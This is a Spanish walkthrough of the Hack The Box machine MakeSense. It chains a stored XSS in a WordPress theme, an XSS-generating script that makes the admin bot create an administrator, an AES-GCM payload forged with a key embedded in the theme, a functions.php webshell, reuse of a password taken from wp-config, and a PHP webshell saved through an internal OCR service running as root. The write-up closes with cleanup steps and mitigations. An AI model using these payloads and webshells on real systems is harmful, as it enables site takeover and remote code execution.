---
Estado: Completada
Plataforma: HackTheBox
SO: Linux (Ubuntu 24.04)
Dificultad: Medium
VectorInicial: XSS almacenado en el panel de WordPress y creación de administrador mediante el navegador del bot
ServicioInicial: WordPress 7.0 con tema webagency
PuertoInicial: 443
Credenciales: walter:JbhHDAEgXvri3! (base de datos y SSH); reutilizada en el servicio OCR
Usuarios: admin, walter, jake
Privesc: Servicio OCR interno ejecutado como root con escritura de ficheros en su docroot
Tecnicas:
  - enumeración WordPress
  - nonce público
  - XSS almacenado
  - robo de sesión de bot
  - creación de administrador
  - editor de temas
  - AES-GCM con clave embebida
  - reutilización de contraseñas
  - PHP built-in server
  - webshell
Herramientas: gomap 2.5.0, curl, python3, cryptography, Pillow, ssh, sqlite3
Fecha: 2026-10-28
---
<img width="367" alt="MakeSense" src="img/makesense.png" />

# MakeSense — Hack The Box

| Dato | Valor |
| --- | --- |
| Sistema | Linux, Ubuntu 24.04 |
| Dificultad | Medium |
| IP asignada | `10.129.246.24` |
| Hostname | `makesense.htb` |
| Servicio web | Apache 2.4.58, WordPress 7.0 |
| PHP | 8.3.6 (observado en el servicio interno) |
| Tema | `webagency` 1.0 |
| Servicio interno | PHP built-in server en `127.0.0.1:8001`, ejecutado como root |

## Flags

Ambas flags se leyeron de la instancia asignada durante esta sesión.

| Flag    | Ruta                    | Valor                              |
| ------- | ----------------------- | ---------------------------------- |
| Usuario | `/home/walter/user.txt` | `[flag omitida]` |
| Root    | `/root/root.txt`        | `[flag omitida]` |

## Alcance y grado de validación

Todo el recorrido se ejecutó contra `10.129.246.24` y `makesense.htb`, que resuelven al mismo host del laboratorio. Se validaron contra la instancia: el escaneo de puertos, la enumeración de WordPress, el XSS almacenado, la ejecución de JavaScript en el navegador del bot, la creación del administrador, la edición del tema, la ejecución de comandos como `www-data`, el acceso SSH como `walter`, la autenticación en el servicio OCR, la escritura del webshell y la ejecución como root.

El puerto `8001` no es alcanzable desde fuera: solo escucha en `127.0.0.1`. Por eso los pasos del servicio OCR se ejecutan desde la sesión SSH de `walter`, no desde la máquina atacante.

## Resumen de la ruta

```text
WordPress 7.0 (443)
  → nonce público y handlers AJAX nopriv
  → formulario de contacto guarda HTML sin sanear
  → columna del panel admin usa nl2br() sin escapar
  → XSS almacenado en la sesión del bot administrador
  → el bot crea un usuario administrator
  → editor de temas → PHP como www-data
  → wp-config.php → contraseña de walter
  → SSH como walter → user.txt
  → servicio OCR en 127.0.0.1:8001 (root)
  → misma contraseña de walter en Basic auth
  → guardado de texto OCR como saved/<nombre>.php
  → PHP built-in server ejecuta el webshell como root
  → root.txt
```

## Preparación del entorno

Se parte de Kali Linux conectada a la VPN de Hack The Box. GoMap no viene instalado de serie, pero se distribuye mediante un repositorio APT firmado oficial:

```bash
sudo apt update
sudo apt install -y \
  python3 python3-pip python3-venv curl ca-certificates gnupg \
  openssh-client sqlite3

curl -fsSL \
  https://nexusfireman.github.io/gomap/gomap-archive-keyring.gpg \
  | sudo gpg --dearmor -o /usr/share/keyrings/gomap-archive-keyring.gpg

echo 'deb [signed-by=/usr/share/keyrings/gomap-archive-keyring.gpg] https://nexusfireman.github.io/gomap stable main' \
  | sudo tee /etc/apt/sources.list.d/gomap.list

sudo apt update
sudo apt install -y gomap
gomap -v
```

En distribuciones sin APT, la alternativa oficial es `go install github.com/NexusFireMan/gomap/v2@latest`. Si `gomap -v` muestra una versión antigua, `gomap --doctor` indica qué binario resuelve el `PATH` y su origen.

Las dependencias Python se instalan en un entorno virtual para no mezclarlas con el sistema:

```bash
python3 -m venv makesense-venv
makesense-venv/bin/pip install cryptography pillow
source makesense-venv/bin/activate
```

Añadimos el nombre del certificado al fichero de hosts. Es un cambio local del laboratorio:

```bash
echo '10.129.246.24 makesense.htb' | sudo tee -a /etc/hosts
```

Las variables usadas en el resto del documento:

```bash
export TARGET=10.129.246.24
export SITE=https://makesense.htb
export LHOST=10.10.16.22   # IP de tun0 en la máquina atacante
export LPORT=9001
```

## Enumeración

### Puertos con GoMap

```bash
mkdir -p makesense && cd makesense
gomap -s -p - --format json --out scan-all.json "$TARGET"
```

Resultado relevante:

```text
22/tcp   ssh    SSH-2.0 OpenSSH 9.6p1 Ubuntu-3ubuntu13.16
443/tcp  https  Apache 2.4.58 (Ubuntu), TLS 1.3, certificado makesense.htb
```

GoMap informó de dos puertos sin resolver por timeout. No eran puertos cerrados, pero tampoco respondieron al escaneo inicial. El puerto `8001` apareció después, únicamente en la interfaz de loopback, al enumerar la máquina como `walter`.

### HTTPS y WordPress

```bash
curl -sk -D headers.txt -o index.html "$SITE/"
grep -iE '^(HTTP|Server|Link)' headers.txt
```

La página principal carga el tema `webagency` y expone la configuración AJAX en línea:

```bash
grep -oE 'webagency_ajax = \{[^}]*\}' index.html
```

```json
{"ajax_url":"https://makesense.htb/wp-admin/admin-ajax.php","nonce":"e540b0c1ee","theme_url":"https://makesense.htb/wp-content/themes/webagency","site_url":"https://makesense.htb"}
```

El nonce no es un secreto: se imprime en el HTML público y los handlers están registrados también con `wp_ajax_nopriv_`. Un visitante sin cuenta puede usarlo.

Enumeración de usuarios por la API REST:

```bash
curl -sk "$SITE/?rest_route=/wp/v2/users&per_page=100" \
  | python3 -c 'import json,sys; [print(u["id"], u["slug"]) for u in json.load(sys.stdin)]'
```

```text
1 admin
3 walter
4 jake
```

`wpscan` identifica WordPress 7.0 y el mismo conjunto de usuarios:

```bash
wpscan --url "$SITE" --disable-tls-checks --no-update -e u --request-timeout 20
```

### JavaScript del tema

```bash
curl -sk -o main.js \
  "$SITE/wp-content/themes/webagency/assets/js/main.js"
curl -sk -o whisper.js \
  "$SITE/wp-content/themes/webagency/assets/js/whisper/whisper-wrapper.js"
```

`main.js` usa tres acciones AJAX:

```text
submit_contact_form
save_voice_raw
save_voice_results
```

`whisper.js` contiene una clave simétrica embebida y el formato de cifrado:

```javascript
const ENCRYPTION_KEY = 'bLs6z8iv3gWpsvyeabFosDjb4YQe7jdU13rI';
```

El servidor deriva la clave con `hash('sha256', WEBAGENCY_ENCRYPTION_KEY, true)` y espera `base64(iv || ciphertext || tag)` con AES-256-GCM, IV de 12 bytes y tag de 16. El IV lo elige el cliente, así que se puede fabricar un payload válido sin interactuar con el navegador.

### Superficie REST y AJAX

El tipo `contact_submission` está expuesto sin autenticación:

```bash
curl -sk "$SITE/?rest_route=/wp/v2/contact_submission&per_page=100" \
  | python3 -c 'import json,sys; d=json.load(sys.stdin); print(len(d)); [print(x["id"], x["slug"]) for x in d]'
```

Se leen los envíos del formulario, pero no los metadatos privados. El contenido sensible está en `wp_postmeta`, que la API no devuelve.

El formulario de contacto acepta envíos sin sesión:

```bash
NONCE=$(curl -sk "$SITE/" | grep -oE '"nonce":"[a-f0-9]+"' | cut -d'"' -f4)

curl -sk -X POST "$SITE/wp-admin/admin-ajax.php" \
  --data-urlencode 'action=submit_contact_form' \
  --data-urlencode "nonce=$NONCE" \
  --data-urlencode 'name=Test User' \
  --data-urlencode 'email=test@example.com' \
  --data-urlencode 'phone=123456789' \
  --data-urlencode 'message=mensaje de prueba'
```

```json
{"success":true,"data":{"message":"Thank you for contacting us! We will get back to you soon.","post_id":69}}
```

La subida de audio valida el contenido: los ficheros PHP renombrados como `.wav` no generan adjunto. El camino útil no es la subida, sino el texto que se guarda y luego se renderiza en el panel.

## Ruta de explotación

### 1. XSS almacenado en el panel de administración

En `functions.php`, el formulario guarda el mensaje sin sanear:

```php
$message = $_POST['message'];
wp_insert_post(array(
    'post_type' => 'contact_submission',
    'post_content' => $message
));
update_post_meta($post_id, '_contact_message', $message);
```

Y el panel lo imprime sin escapar, tanto en la columna del listado como en el meta box:

```php
case 'message_text':
    $message = get_post_meta($post_id, '_contact_message', true);
    echo '<div style="max-height: 100px; overflow-y: auto;">' . nl2br($message) . '</div>';
```

`nl2br()` solo convierte saltos de línea en `<br>`; no escapa HTML. Lo mismo ocurre con `_voice_summary` y `_voice_transcription`, que se imprimen en crudo.

Enviamos un mensaje con una etiqueta que carga un recurso externo:

```bash
curl -sk -X POST "$SITE/wp-admin/admin-ajax.php" \
  --data-urlencode 'action=submit_contact_form' \
  --data-urlencode "nonce=$NONCE" \
  --data-urlencode 'name=Probe' \
  --data-urlencode 'email=probe@example.com' \
  --data-urlencode 'phone=000' \
  --data-urlencode "message=<img src=\"http://$LHOST:$LPORT/contact-xss\">"
```

Levantamos un listener:

```bash
python3 -m http.server "$LPORT" --bind "$LHOST"
```

El bot visita el listado de envíos aproximadamente cada 60 segundos. En el log aparecen peticiones desde la IP del objetivo:

```text
10.129.246.24 - - "GET /contact-xss HTTP/1.1" 404 -
```

Eso confirma que el navegador del bot renderiza el HTML almacenado. La ejecución de JavaScript se confirma en la sección siguiente: el payload de creación de administrador también usa `onerror` en el mismo campo y el bot responde con `/userstatus-200`.

### 2. Del XSS a administrador de WordPress

El bot mantiene una sesión autenticada en `wp-admin`. El payload pide `user-new.php`, extrae el nonce `_wpnonce_create-user` y envía el formulario con `role=administrator`:

```python
#!/usr/bin/env python3
"""Genera el payload XSS que crea un administrador en la sesión del bot."""
import sys

CALLBACK = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:9001"
USER = sys.argv[2] if len(sys.argv) > 2 else "pwned"
PASS = sys.argv[3] if len(sys.argv) > 3 else "Pwn3d!MakeSense2026"
MAIL = sys.argv[4] if len(sys.argv) > 4 else "pwned@example.com"

js = (
    "fetch('/wp-admin/user-new.php',{credentials:'include'})"
    ".then(r=>r.text())"
    ".then(t=>{"
    "var d=new DOMParser().parseFromString(t,'text/html');"
    "var n=d.getElementsByName('_wpnonce_create-user')[0];"
    "if(!n){new Image().src='" + CALLBACK + "/nononce';return;}"
    "var b=new URLSearchParams();"
    "b.set('action','createuser');"
    "b.set('_wpnonce_create-user',n.value);"
    "b.set('_wp_http_referer','/wp-admin/user-new.php');"
    "b.set('user_login','" + USER + "');"
    "b.set('email','" + MAIL + "');"
    "b.set('pass1','" + PASS + "');"
    "b.set('pass2','" + PASS + "');"
    "b.set('role','administrator');"
    "b.set('createuser','Add New User');"
    "return fetch('/wp-admin/user-new.php',{method:'POST',credentials:'include',"
    "headers:{'Content-Type':'application/x-www-form-urlencoded'},body:b.toString()})"
    ".then(r2=>{new Image().src='" + CALLBACK + "/userstatus-'+r2.status;})"
    "})"
    ".catch(e=>{new Image().src='" + CALLBACK + "/usererr';})"
)

print('<img src=x onerror="' + js + '">')
```

Guardar el bloque como `xss_create_admin.py` y enviarlo como mensaje del formulario:

```bash
PAYLOAD=$(python3 xss_create_admin.py "http://$LHOST:$LPORT")
curl -sk -X POST "$SITE/wp-admin/admin-ajax.php" \
  --data-urlencode 'action=submit_contact_form' \
  --data-urlencode "nonce=$NONCE" \
  --data-urlencode 'name=Probe' \
  --data-urlencode 'email=probe@example.com' \
  --data-urlencode 'phone=000' \
  --data-urlencode "message=$PAYLOAD"
```

En el siguiente ciclo del bot llega la confirmación:

```text
10.129.246.24 - - "GET /userstatus-200 HTTP/1.1" 404 -
```

Ese callback confirma a la vez que el navegador ejecuta JavaScript en el contexto de `makesense.htb` y que el `POST` de creación de usuario se completó con estado 200.

Verificamos el acceso:

```bash
curl -sk -c cookies.txt "$SITE/wp-login.php" -o /dev/null
curl -sk -b cookies.txt -c cookies.txt -o /dev/null \
  -w '%{http_code} %{redirect_url}\n' \
  -d 'log=pwned' \
  -d 'pwd=Pwn3d!MakeSense2026' \
  -d 'wp-submit=Log In' \
  -d "redirect_to=$SITE/wp-admin/" \
  -d 'testcookie=1' \
  "$SITE/wp-login.php"
```

La redirección a `wp-admin` y el panel con título `Dashboard` confirman la sesión de administrador.

Variante equivalente: en lugar del mensaje del formulario, se puede inyectar el XSS en `_voice_summary` forjando el payload AES-GCM con la clave embebida. El servidor acepta cualquier IV y cualquier resumen, y la columna `summary` también imprime el valor sin escapar:

```python
#!/usr/bin/env python3
"""Forja el payload AES-256-GCM que espera save_voice_results."""
import base64
import hashlib
import json
import sys

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KEY = b"bLs6z8iv3gWpsvyeabFosDjb4YQe7jdU13rI"


def main() -> None:
    transcription = sys.argv[1] if len(sys.argv) > 1 else "test"
    summary = sys.argv[2] if len(sys.argv) > 2 else "test"
    key = hashlib.sha256(KEY).digest()
    iv = b"\x00" * 12
    payload = json.dumps(
        {"transcription": transcription, "summary": summary}
    ).encode()
    ct = AESGCM(key).encrypt(iv, payload, None)
    print(base64.b64encode(iv + ct).decode())


if __name__ == "__main__":
    main()
```

Guardar el bloque como `encrypt_payload.py` y usarlo así:

```bash
# Crear un envío de tipo contact_submission y obtener su post_id
PID=$(curl -sk -X POST "$SITE/wp-admin/admin-ajax.php" \
  --data-urlencode 'action=submit_contact_form' \
  --data-urlencode "nonce=$NONCE" \
  --data-urlencode 'name=Voice' \
  --data-urlencode 'email=voice@example.com' \
  --data-urlencode 'phone=000' \
  --data-urlencode 'message=voice' \
  | python3 -c 'import json,sys; print(json.load(sys.stdin)["data"]["post_id"])')

PL=$(python3 encrypt_payload.py '<img src=x onerror=alert(1)>' 'summary')
curl -sk -X POST "$SITE/wp-admin/admin-ajax.php" \
  --data-urlencode 'action=save_voice_results' \
  --data-urlencode "nonce=$NONCE" \
  --data-urlencode "post_id=$PID" \
  --data-urlencode "encrypted_payload=$PL"
```

`save_voice_results` solo exige que `post_id` exista y sea de tipo `contact_submission`; no valida que el payload provenga del navegador ni que el audio se haya subido. En esta variante se observó una petición `/onerror` en el listener, lo que confirma la ejecución de JavaScript desde el resumen almacenado.

### 3. Del administrador a RCE como www-data

Con sesión de administrador, `Ajustes → Editor de archivos del tema` permite editar `functions.php`. Antes de modificarlo se guarda una copia del original para poder restaurarlo. Se añade una acción AJAX accesible sin autenticación:

```php
add_action('wp_ajax_nopriv_wglab', 'wglab');
add_action('wp_ajax_wglab', 'wglab');
function wglab() {
    if (isset($_REQUEST['c'])) {
        echo '<pre>';
        system($_REQUEST['c'] . ' 2>&1');
        echo '</pre>';
    }
    wp_die();
}
```

Desde la interfaz se pega el bloque al final de `functions.php` y se pulsa `Update File`. También se puede hacer por HTTP: el formulario del editor incluye un nonce y los campos `action=update`, `file=functions.php`, `theme=webagency` y `newcontent`. La respuesta correcta es un `302` a `theme-editor.php?a=1&theme=webagency&file=functions.php`.

Comprobación:

```bash
curl -sk --get \
  --data-urlencode 'action=wglab' \
  --data-urlencode 'c=id;hostname;uname -a' \
  "$SITE/wp-admin/admin-ajax.php"
```

```text
<pre>uid=33(www-data) gid=33(www-data) groups=33(www-data)
makesense.htb
Linux makesense.htb 6.8.0-124-generic ... x86_64 GNU/Linux
</pre>
```

Ya hay ejecución de comandos como el usuario del servicio web. Es un webshell temporal de laboratorio: se elimina al terminar.

### 4. Credenciales de walter y flag de usuario

`wp-config.php` es legible por `www-data` y contiene credenciales de base de datos:

```bash
curl -sk --get \
  --data-urlencode 'action=wglab' \
  --data-urlencode 'c=grep -E "DB_USER|DB_PASSWORD" /var/www/html/wp-config.php' \
  "$SITE/wp-admin/admin-ajax.php"
```

```php
define( 'DB_USER', 'walter' );
define( 'DB_PASSWORD', 'JbhHDAEgXvri3!' );
```

La contraseña de la base de datos es también la del sistema:

```bash
ssh walter@10.129.246.24
```

```text
uid=1000(walter) gid=1000(walter) groups=1000(walter)
```

```bash
cat /home/walter/user.txt
```

```text
[flag omitida]
```

Enumeración de escalada como `walter`:

```bash
sudo -n -l          # pide contraseña
sudo -l             # "user walter may not run sudo on makesense"
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

No hay reglas `sudo`, los SUID son los estándar de Ubuntu y las capabilities no ofrecen una vía directa. La escalada está en un servicio local.

### 5. Servicio OCR ejecutado como root

```bash
ss -tlnp
ps -eo user,pid,ppid,args | grep -E 'php|ocr'
```

```text
LISTEN ... 127.0.0.1:8001
root  1402  1401  /bin/bash /root/.scripts/start_ocr4.sh
root  1415  1402  php -S 127.0.0.1:8001 -t /root/ocr4/
```

El servicio lo arranca `cron` mediante `/root/.scripts/start_ocr4.sh` y sirve `/root/ocr4/` con el servidor integrado de PHP, como root. Solo escucha en loopback y exige Basic auth:

```bash
curl -s -i http://127.0.0.1:8001/ | head -20
```

```text
HTTP/1.0 401 Unauthorized
X-Powered-By: PHP/8.3.6
WWW-Authenticate: Basic realm="OCR Protected"
```

La contraseña de `walter` está reutilizada:

```bash
curl -s -o /dev/null -w '%{http_code}\n' \
  -u 'walter:JbhHDAEgXvri3!' http://127.0.0.1:8001/
```

```text
200
```

### 6. Del servicio OCR a root

La aplicación dibuja texto en un canvas y lo envía como `data:image/png;base64,...` en el campo `canvas_image`. Devuelve el texto reconocido por Tesseract, un identificador `ocr_id` y un formulario para guardarlo:

```html
<form method="post">
  <input type="hidden" name="ocr_id" value="ocr_...">
  <input type="text" name="filename" placeholder="result.txt" required>
  <button type="submit" name="save_output">Save</button>
</form>
```

El guardado está ligado a la cookie `PHPSESSID` de la sesión que hizo el reconocimiento. La ruta se normaliza a `basename`, así que no se puede salir de `saved/`, pero el nombre y la extensión son libres:

```text
Saved as: saved/rootme.php
```

El docroot del servidor integrado es `/root/ocr4/`, y `saved/` está dentro. PHP ejecuta cualquier `.php` solicitado bajo el docroot, de modo que el fichero se ejecuta como root.

El contenido del fichero es el texto reconocido. Para que sea PHP válido hay que conseguir que Tesseract lo transcriba exactamente. Se renderiza el payload con una fuente monoespaciada grande y se comprueba el resultado antes de guardarlo:

```python
#!/usr/bin/env python3
"""Genera una imagen con el payload PHP para el OCR."""
from PIL import Image, ImageDraw, ImageFont

TEXT = "<?php system($_GET['c']); ?>"
FONT = "/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf"

font = ImageFont.truetype(FONT, 28)
bbox = font.getbbox(TEXT)
img = Image.new("RGB", (bbox[2] - bbox[0] + 40, bbox[3] - bbox[1] + 40), "white")
ImageDraw.Draw(img).text(
    (20 - bbox[0], 20 - bbox[1]), TEXT, font=font, fill="black"
)
img.save("payload.png")
print("payload.png")
```

Guardar el bloque como `ocr_payload.py`, ejecutarlo y comprobar la transcripción antes de guardar. Los comandos siguientes se ejecutan en la sesión SSH de `walter`, porque el servicio solo escucha en loopback:

```bash
B64=$(base64 -w0 payload.png)

# 1) Reconocer: guarda la cookie de sesión y obtiene el ocr_id
curl -s -u 'walter:JbhHDAEgXvri3!' -c /tmp/ocr.cookies \
  -X POST http://127.0.0.1:8001/ \
  --data-urlencode "canvas_image=data:image/png;base64,$B64" \
  -o /tmp/ocr.html

ID=$(grep -oE 'ocr_[a-f0-9.]+' /tmp/ocr.html | head -1)

# 2) Comprobar que el OCR devolvió exactamente el payload
grep -A1 'output-text' /tmp/ocr.html

# 3) Guardar como PHP dentro de saved/
curl -s -u 'walter:JbhHDAEgXvri3!' -b /tmp/ocr.cookies \
  -X POST http://127.0.0.1:8001/ \
  -d "ocr_id=$ID" \
  -d 'filename=rootme.php' \
  -d 'save_output=Save' \
  -o /tmp/save.html

grep -oE 'Saved as:[^<]*' /tmp/save.html
```

```text
Saved as: saved/rootme.php
```

Ejecución:

```bash
curl -s -u 'walter:JbhHDAEgXvri3!' \
  'http://127.0.0.1:8001/saved/rootme.php?c=id'
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

Lectura de la flag:

```bash
curl -s -u 'walter:JbhHDAEgXvri3!' \
  'http://127.0.0.1:8001/saved/rootme.php?c=cat%20/root/root.txt'
```

```text
[flag omitida]
```

Detalle práctico: con 28 y 36 píxeles el OCR devolvió el payload carácter por carácter; con 44 píxeles introdujo saltos y errores. Siempre hay que verificar el bloque `output-text` antes de guardar, porque un solo carácter alterado invalida el PHP.

## Limpieza

El webshell se elimina con el propio webshell y se comprueba que ya no existe:

```bash
curl -s -u 'walter:JbhHDAEgXvri3!' \
  'http://127.0.0.1:8001/saved/rootme.php?c=rm%20-f%20/root/ocr4/saved/rootme.php'

curl -s -o /dev/null -w '%{http_code}\n' \
  -u 'walter:JbhHDAEgXvri3!' \
  'http://127.0.0.1:8001/saved/rootme.php?c=id'
```

```text
404
```

En el WordPress:

1. Restaurar `functions.php` con la copia guardada antes de añadir `wglab` y confirmar que la acción ya no responde.
2. Eliminar el usuario `pwned` desde `wp-admin` o con `wp user delete pwned --yes`.
3. Borrar los envíos de prueba y el adjunto de audio creado durante la enumeración.
4. Detener el listener local de la máquina atacante.

Las instancias efímeras de Hack The Box descartan su estado al apagarse, pero dejar el tema y los usuarios como estaban evita arrastrar cambios si la instancia se reutiliza.

## Mitigaciones

1. Escapar toda salida con `esc_html()`, `esc_attr()` o `wp_kses()`; `nl2br()` no es una función de saneamiento. El mensaje del formulario debe validarse y escaparse tanto en el listado como en el meta box.
2. No imprimir en crudo `_voice_summary` ni `_voice_transcription`.
3. No embeber claves simétricas en JavaScript. Si se necesita cifrado de extremo a extremo, la clave no puede estar en el cliente y el servidor debe autorizar cada operación por usuario y por recurso.
4. Tratar los nonces como protección CSRF, no como autenticación. Los handlers `nopriv` deben tener sus propias comprobaciones de autorización.
5. Restringir la exposición REST de `contact_submission` con `show_in_rest => false` o un `permission_callback` que exija capacidad.
6. Ejecutar el bot con una cuenta dedicada de mínimos privilegios y no reutilizar una sesión de administrador para renderizar contenido enviado por terceros.
7. Deshabilitar el editor de ficheros en producción con `define('DISALLOW_FILE_EDIT', true);` y aplicar el principio de menor privilegio a los administradores.
8. No reutilizar la contraseña de la base de datos como contraseña del sistema operativo; rotarla y almacenarla fuera del docroot.
9. Ejecutar los servicios internos con un usuario sin privilegios. Un servicio que escribe ficheros controlados por el usuario dentro de su propio docroot no debe correr como root.
10. Servir los ficheros generados desde un directorio sin ejecución de PHP (`php_admin_flag engine off` en Apache, o un docroot separado) y validar nombre y extensión.
11. Restringir la escucha en loopback a procesos que realmente la necesiten y añadir autenticación fuerte, no una contraseña reutilizada.

## Referencias

- GoMap, repositorio oficial e instrucciones de instalación: https://github.com/NexusFireMan/gomap
- WordPress REST API Handbook: https://developer.wordpress.org/rest-api/
- WordPress, `wp_kses()`: https://developer.wordpress.org/reference/functions/wp_kses/
- WordPress, `wp_create_nonce()` y verificación de nonces: https://developer.wordpress.org/reference/functions/wp_create_nonce/
- PHP, servidor web integrado: https://www.php.net/manual/en/features.commandline.webserver.php
- Tesseract OCR, documentación: https://tesseract-ocr.github.io/
- OWASP, Cross Site Scripting: https://owasp.org/www-community/attacks/xss/
- OWASP, Cross-Site Request Forgery Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- Hack The Box, MakeSense: https://app.hackthebox.com/machines/MakeSense
